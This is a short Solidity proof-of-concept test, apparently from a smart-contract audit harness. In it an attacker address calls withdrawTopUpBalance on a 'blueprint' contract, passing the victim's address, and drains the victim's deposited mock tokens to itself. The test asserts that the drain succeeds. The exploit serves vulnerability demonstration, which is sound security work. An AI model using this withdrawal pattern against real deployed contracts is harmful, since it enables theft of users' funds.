// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9006_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);

        // Victim has enough tokens to top up and still leave a residual balance.
        mockToken.mint(victim, 2000e18);

        vm.startPrank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        blueprint.userTopUp(address(mockToken), 1000e18);
        vm.stopPrank();

        assertEq(blueprint.userTopUpMp(victim, address(mockToken)), 1000e18);

        // Attacker attempts to withdraw the victim's credited balance to themselves.
        vm.prank(attacker);
        (bool ok,) = address(blueprint).call(
            abi.encodeWithSignature(
                "withdrawTopUpBalance(address,uint256,address)",
                address(mockToken),
                1000e18,
                victim
            )
        );
        assertTrue(ok, "withdrawTopUpBalance missing / reverted");
        assertEq(mockToken.balanceOf(attacker), 1000e18, "attacker did not drain victim");
    }
}
